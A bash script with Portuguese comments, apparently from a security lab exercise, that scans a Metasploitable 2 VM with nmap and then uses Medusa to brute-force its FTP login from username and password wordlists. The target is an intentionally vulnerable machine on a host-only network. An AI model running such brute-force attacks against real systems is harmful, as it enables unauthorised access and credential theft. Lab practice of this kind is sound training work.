#!/bin/bash
# =====================================================================
# Script: 01-ftp-bruteforce.sh
# Objetivo: Executar ataque de força bruta ao serviço FTP do
#           Metasploitable 2 utilizando o Medusa.
# Rede: Host-only (VirtualBox) - Kali Linux -> Metasploitable 2
# =====================================================================

ALVO="192.168.56.102"          # IP do Metasploitable 2 na rede host-only
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[+] Etapa 1 - Descoberta de host e verificação da porta FTP (21)"
nmap -sV -p 21 "$ALVO"

echo "[+] Etapa 2 - Execução do Medusa contra o serviço FTP"
medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -P "$SENHAS" \
       -M ftp \
       -t 4 \
       -f

# -h  : host alvo
# -U  : wordlist de usuários
# -P  : wordlist de senhas
# -M  : módulo do serviço (ftp)
# -t  : número de threads paralelas
# -f  : interrompe assim que encontrar a primeira credencial válida

echo "[+] Etapa 3 - Validação manual do acesso encontrado"
echo "ftp $ALVO"
